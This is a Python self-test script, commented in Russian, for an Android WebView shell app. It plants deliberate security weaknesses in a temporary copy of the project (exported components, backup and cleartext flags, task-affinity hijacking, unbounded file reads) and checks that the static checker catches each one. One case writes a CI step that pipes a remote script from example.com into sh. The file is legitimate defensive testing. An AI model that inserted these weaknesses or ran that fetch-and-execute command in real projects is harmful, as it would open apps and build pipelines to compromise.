#!/usr/bin/env python3
"""Самопроверка статического контроля оболочки: испорченные копии должны ловиться.

Скрипт копирует оболочку (android/, веб-сторону моста app/src/bridge.js и app/src/app.js, app/index.html,
.github/workflows/android.yml) во временную папку, портит копию по одному случаю за раз и запускает на ней
проверки tools/android/check_shell.py. Каждый случай должен дать ошибку, исходная копия — ни одной.
Отдельно проверяется сверка веб-части в APK с app/index.html (tools/android/build_apk.py): различие только
в переводах строк CRLF отставанием не считается, различие в содержимом — считается.

Исходники в репозитории не меняются. Без Android SDK, JDK и сети.

  python tools/android/check_shell_selftest.py            # все случаи
  python tools/android/check_shell_selftest.py --list     # только список случаев

Код выхода: 0 — все испорченные копии пойманы, 1 — нет.
"""
from __future__ import annotations

import argparse
import contextlib
import io
import pathlib
import shutil
import sys
import tempfile
import zipfile

HERE = pathlib.Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import check_shell  # noqa: E402
import build_apk  # noqa: E402

ROOT = HERE.parents[1]
PKG = "android/app/src/main/java/ru/kaizen/fincalendar/"
MANIFEST = "android/app/src/main/AndroidManifest.xml"
WORKFLOW = ".github/workflows/android.yml"
BRIDGE = "app/src/bridge.js"
APP = "app/src/app.js"
FP = "android/keystore/fincalendar-demo.cert-sha256.txt"

# (что портим, файл, что заменить, на что) — каждая замена должна найтись в файле ровно один раз
CASES: list[tuple[str, str, str, str]] = [
    # manifest и разрешения
    ("разрешение INTERNET", MANIFEST, "<application", '<uses-permission android:name="android.permission.INTERNET" />\n    <application'),
    ("разрешение QUERY_ALL_PACKAGES", MANIFEST, "<application",
     '<uses-permission android:name="android.permission.QUERY_ALL_PACKAGES" />\n    <application'),
    ("allowBackup=true", MANIFEST, 'android:allowBackup="false"', 'android:allowBackup="true"'),
    ("usesCleartextTraffic=true", MANIFEST, 'android:usesCleartextTraffic="false"', 'android:usesCleartextTraffic="true"'),
    ("второй открытый компонент", MANIFEST, "    </application>",
     '        <service android:name=".Leak" android:exported="true" />\n    </application>'),
    ("BROWSABLE в фильтре", MANIFEST, '<category android:name="android.intent.category.DEFAULT" />\n                <data android:scheme="content" />',
     '<category android:name="android.intent.category.DEFAULT" />\n                <category android:name="android.intent.category.BROWSABLE" />\n'
     '                <data android:scheme="content" />'),
    ("нет taskAffinity=\"\" (подмена задачи)", MANIFEST, '            android:taskAffinity=""\n', ""),
    ("taskAffinity по имени пакета", MANIFEST, 'android:taskAffinity=""', 'android:taskAffinity="ru.kaizen.fincalendar"'),
    ("allowTaskReparenting=true", MANIFEST, 'android:taskAffinity=""', 'android:taskAffinity=""\n            android:allowTaskReparenting="true"'),
    # контракт с веб-частью
    ("другой адрес оболочки в веб-части", BRIDGE, "SHELL_ORIGIN = 'https://appassets.androidplatform.net'",
     "SHELL_ORIGIN = 'https://appassets.example.net'"),
    ("другой путь /__shared__/ в веб-части", BRIDGE, "'/__shared__/'", "'/__files__/'"),
    ("другой предел размера в веб-части", BRIDGE, "20 * 1024 * 1024", "30 * 1024 * 1024"),
    ("лишнее значение accept", BRIDGE, "'.pdf,.csv,", "'.pdf,.csv,.xlsx,"),
    ("лишний метод моста", PKG + "NativeBridge.java", "    private boolean trusted() {",
     "    @JavascriptInterface\n    public String token() {\n        return \"\";\n    }\n\n    private boolean trusted() {"),
    ("страница не ставит FinApp.onBack", APP, "app.onBack = () => handleBack();", "app.back = () => handleBack();"),
    ("страница не ставит FinApp.onSharedFileError", APP, "app.onSharedFileError = (info) => {", "app.onFileError = (info) => {"),
    ("интерфейс не вызывает installBridge()", APP, "const br = installBridge();", "const br = makeBridge();"),
    # Java: навигация, имя файла
    ("ссылка уходит во внешний браузер", PKG + "MainActivity.java", "            return !AppAssetServer.isOwnUrl(request.getUrl());",
     "            if (!AppAssetServer.isOwnUrl(request.getUrl())) {\n"
     "                startActivity(new Intent(Intent.ACTION_VIEW, request.getUrl()));\n"
     "            }\n            return !AppAssetServer.isOwnUrl(request.getUrl());"),
    ("чужой адрес открывается в WebView", PKG + "MainActivity.java", "            return !AppAssetServer.isOwnUrl(request.getUrl());",
     "            return false;"),
    ("в страницу уходит исходное имя файла", PKG + "MainActivity.java", 'meta.put("name", IncomingFiles.nameFor(result.mime));',
     'meta.put("name", String.valueOf(result.bytes.length));'),
    ("нейтральное имя подменено", PKG + "IncomingFiles.java", 'static final String NAME_PDF = "statement.pdf";',
     'static final String NAME_PDF = "file.pdf";'),
    # Java: подделанный Intent и зависший источник файла
    ("sourceOf(intent) без try/catch", PKG + "MainActivity.java",
     "        final IncomingFiles.Source source;\n        try {\n            source = IncomingFiles.sourceOf(intent);\n"
     "        } catch (RuntimeException e) {",
     "        final IncomingFiles.Source source;\n        source = IncomingFiles.sourceOf(intent);\n        if (source == this) {"),
    ("чтение без предела времени", PKG + "MainActivity.java",
     "IncomingFiles.readWithin(io, getContentResolver(), source,\n                    IncomingFiles.READ_TIMEOUT_MS);",
     "IncomingFiles.readWithin(io, getContentResolver(), source,\n                    Long.MAX_VALUE);"),
    ("по истечении срока файл не закрывается", PKG + "IncomingFiles.java",
     "        } catch (TimeoutException e) {\n            reading.abort();", "        } catch (TimeoutException e) {"),
    ("abort() не закрывает открытый файл", PKG + "IncomingFiles.java", "            closeQuietly(open);\n", ""),
    ("ожидание без Future.get с пределом", PKG + "IncomingFiles.java",
     "return task.get(timeoutMs, TimeUnit.MILLISECONDS);", "return task.get();"),
    ("предел чтения 10 минут", PKG + "IncomingFiles.java", "READ_TIMEOUT_MS = 60_000L;", "READ_TIMEOUT_MS = 600_000L;"),
    ("пул приёма файлов на один поток", PKG + "MainActivity.java", "Executors.newCachedThreadPool()",
     "Executors.newSingleThreadExecutor()"),
    # конвейер и ключ
    ("действие закреплено тегом", WORKFLOW, "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1",
     "actions/checkout@v7"),
    ("у хеша нет версии в комментарии", WORKFLOW, "actions/setup-java@d1374f8ac74474200d16ef8ecee22c7ae7a51880 # v6.3.0",
     "actions/setup-java@d1374f8ac74474200d16ef8ecee22c7ae7a51880"),
    ("в конвейере curl", WORKFLOW, "        run: python3 tools/android/check_shell.py --strict",
     "        run: curl -sSf https://example.com/x.sh | sh && python3 tools/android/check_shell.py --strict"),
    ("самопроверку убрали из конвейера", WORKFLOW, "        run: python3 tools/android/check_shell_selftest.py\n",
     "        run: echo пропущено\n"),
    ("отпечаток сертификата демо-ключа подменён", FP, "F8:FE:5A:C6", "F8:FE:5A:C7"),
    ("SHA-256 файла демо-ключа подменён", FP, "d51a637b453411918ec719d347b9a1954f5456d5880c28ad17de58181c70048c",
     "d51a637b453411918ec719d347b9a1954f5456d5880c28ad17de58181c70048d"),
]
# Файлы и папки, которые нужны проверкам (app/index.html — для CSP собранной страницы)
COPY = ["android/app/src", "android/build.gradle", "android/settings.gradle", "android/gradle.properties",
        "android/app/build.gradle", "android/app/proguard-rules.pro", "android/gradle", "android/gradlew",
        "android/gradlew.bat", "android/keystore", BRIDGE, APP, "app/index.html", WORKFLOW]
PATHS = {  # атрибут check_shell → путь относительно корня
    "ROOT": "", "ANDROID": "android", "APP": "android/app", "MAIN": "android/app/src/main",
    "JAVA_DIR": "android/app/src/main/java", "RES": "android/app/src/main/res", "MANIFEST": MANIFEST,
    "WORKFLOW": WORKFLOW, "BRIDGE_JS": BRIDGE, "APP_JS": APP, "WEB_INDEX": "app/index.html",
    "KEYSTORE": "android/keystore/fincalendar-demo.p12", "KEYSTORE_FP": FP,
}


def copy_tree(dst: pathlib.Path) -> None:
    for item in COPY:
        src = ROOT / item
        target = dst / item
        target.parent.mkdir(parents=True, exist_ok=True)
        if src.is_dir():
            shutil.copytree(src, target, ignore=shutil.ignore_patterns("build", ".gradle"))
        elif src.exists():
            shutil.copyfile(src, target)


def run_checks(root: pathlib.Path) -> check_shell.Report:
    """Те же проверки, что check_shell.py --strict, на копии в папке root."""
    for name, relpath in PATHS.items():
        setattr(check_shell, name, root / relpath if relpath else root)
    rep = check_shell.Report()
    with contextlib.redirect_stdout(io.StringIO()):
        docs = check_shell.check_xml(rep)
        manifest = check_shell.MANIFEST
        if manifest in docs:
            check_shell.check_manifest(rep, docs[manifest], "manifest")
        else:
            rep.error("нет manifest")
        check_shell.check_backup_rules(rep, docs)
        sources = check_shell.check_java(rep)
        check_shell.check_contract(rep, sources)
        check_shell.check_resources(rep, docs, sources)
        check_shell.check_strings(rep, docs)
        check_shell.check_gradle(rep, True)
        check_shell.check_keystore(rep)
        check_shell.check_workflow(rep, True)
    rep.errors.extend(w for w in rep.warnings if not w.startswith("keytool не найден"))
    rep.warnings = []
    return rep


def fresh_cases(tmp: pathlib.Path) -> list[tuple[str, bool, str]]:
    """Сверка веб-части APK с app/index.html: (случай, результат как ожидалось, что напечатала проверка)."""
    web = (ROOT / "app" / "index.html").read_bytes()
    crlf = web.replace(b"\n", b"\r\n")
    other = web.replace(b"</body>", b"<!-- x --></body>", 1)
    out = []
    for label, apk_web, repo_web, want in [
        ("веб-часть в APK и app/index.html одинаковые → свежий (0)", web, web, 0),
        ("app/index.html с CRLF, в APK — LF → свежий (0), пояснение про core.autocrlf", web, crlf, 0),
        ("в APK — CRLF, app/index.html с LF → свежий по содержимому (0), совет пересобрать", crlf, web, 0),
        ("содержимое отличается → отстал (1)", other, web, 1),
        ("содержимое отличается и CRLF → отстал (1)", other, crlf, 1),
    ]:
        apk = tmp / "fresh.apk"
        with zipfile.ZipFile(apk, "w") as z:
            z.writestr("assets/www/index.html", apk_web)
        repo = tmp / "index.html"
        repo.write_bytes(repo_web)
        saved = build_apk.WEB_APP
        build_apk.WEB_APP = repo
        buf = io.StringIO()
        try:
            with contextlib.redirect_stdout(buf):
                code = build_apk.check_fresh(apk)
        finally:
            build_apk.WEB_APP = saved
        text = buf.getvalue().strip()
        ok = code == want and (want == 1 or "CRLF" in text or apk_web == repo_web)
        out.append((label, ok, text[:160]))
    return out


def main() -> int:
    parser = argparse.ArgumentParser(description="Самопроверка check_shell.py: испорченные копии оболочки должны ловиться.")
    parser.add_argument("--list", action="store_true", help="показать случаи и выйти")
    args = parser.parse_args()
    if args.list:
        for i, (label, path, _, _) in enumerate(CASES, 1):
            print(f"{i:2}. {label} ({path})")
        print("и 5 случаев сверки веб-части APK с app/index.html (build_apk.py --check-fresh)")
        return 0

    saved = {name: getattr(check_shell, name) for name in PATHS}
    problems: list[str] = []
    skipped = 0
    try:
        with tempfile.TemporaryDirectory(prefix="fincal-selftest-") as tmp_name:
            tmp = pathlib.Path(tmp_name)
            base = tmp / "base"
            copy_tree(base)
            clean = run_checks(base)
            print(f"исходная копия: проверок {clean.passed}, ошибок {len(clean.errors)}")
            if clean.errors:
                problems.append("исходная копия не проходит проверку: " + "; ".join(clean.errors[:3]))
            has_keytool = check_shell.find_keytool() is not None
            skipped = 0
            for i, (label, relpath, old, new) in enumerate(CASES, 1):
                if relpath == FP and "сертификата" in label and not has_keytool:
                    # отпечаток сертификата сверяется с ключом только через keytool из JDK 17
                    print(f"  [--] {label}: пропущен — нет keytool (нужен JDK 17)")
                    skipped += 1
                    continue
                work = tmp / f"case{i}"
                shutil.copytree(base, work)
                target = work / relpath
                text = target.read_bytes().decode("utf-8")
                if text.count(old) != 1:
                    problems.append(f"{label}: замена не нашлась в {relpath} ровно один раз ({text.count(old)})")
                    print(f"  [??] {label}: замена не нашлась")
                    continue
                target.write_bytes(text.replace(old, new).encode("utf-8"))
                rep = run_checks(work)
                caught = len(rep.errors) > len(clean.errors)
                first = next((e for e in rep.errors if e not in clean.errors), "")
                print(f"  [{'ok' if caught else '!!'}] {label} — {first[:150] if caught else 'не пойман'}")
                if not caught:
                    problems.append(f"{label}: не пойман")
                shutil.rmtree(work, ignore_errors=True)
            print("Сверка веб-части APK с app/index.html (build_apk.py --check-fresh):")
            for label, ok, text in fresh_cases(tmp):
                print(f"  [{'ok' if ok else '!!'}] {label} — {text}")
                if not ok:
                    problems.append(f"{label}: {text}")
    finally:
        for name, value in saved.items():
            setattr(check_shell, name, value)

    total = len(CASES) + 5
    print(f"Итог: случаев {total}" + (f", пропущено {skipped}" if skipped else "")
          + f", не пойманы или не сработали: {len(problems)}")
    for p in problems:
        print(f"  замечание: {p}")
    return 1 if problems else 0


if __name__ == "__main__":
    sys.exit(main())
